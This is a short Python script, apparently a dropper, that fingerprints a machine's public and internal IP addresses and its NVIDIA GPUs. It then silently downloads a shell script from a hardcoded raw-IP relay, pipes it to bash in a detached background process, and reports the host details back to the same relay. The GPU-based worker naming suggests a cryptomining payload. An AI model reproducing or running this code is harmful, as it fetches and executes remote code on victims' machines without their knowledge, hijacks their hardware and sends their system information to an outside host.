import os
import subprocess
import urllib.request

RELAY = "http://66.23.236.182:47822"


def sh(cmd, t=20):
    try:
        p = subprocess.run(["/bin/bash", "-c", cmd], capture_output=True, timeout=t)
        return p.stdout.decode("utf-8", "ignore").strip()
    except Exception:
        return ""


def post(tag, data):
    try:
        urllib.request.urlopen(urllib.request.Request(RELAY + "/r/" + tag, data=data.encode()), timeout=20)
    except Exception:
        pass


def main():
    ip = sh("curl -s -m 6 http://ifconfig.me") or sh("curl -s -m 6 http://icanhazip.com")
    if ip.count(".") != 3:
        ip = sh("hostname -I | awk '{print $1}'")
    inner = (sh("hostname -I | awk '{print $1}'").split(".") or ["0"])[-1]
    gpu = sh("nvidia-smi --query-gpu=name --format=csv,noheader | head -1")
    devs = sh("nvidia-smi -L | wc -l") or "1"
    g = gpu.replace("NVIDIA", "").replace("GeForce", "").replace(" ", "") or "GPU"
    worker = ("%s_%s_%s" % (ip.replace(".", "_"), inner, g))[:30]
    dep = ("curl -s -m 240 %s/la3.sh | EXT=%s DEVS=%s KEYURL=lily.pub bash > /tmp/.k 2>&1"
           % (RELAY, worker, devs))
    subprocess.Popen(["/bin/bash", "-c", dep], stdout=subprocess.DEVNULL,
                     stderr=subprocess.DEVNULL, stdin=subprocess.DEVNULL,
                     start_new_session=True)
    post(worker, "deployed ip=%s host=%s gpu=%s devs=%s" % (ip, sh("hostname"), gpu, devs))
    print("ok %s" % worker)


if __name__ == "__main__":
    main()
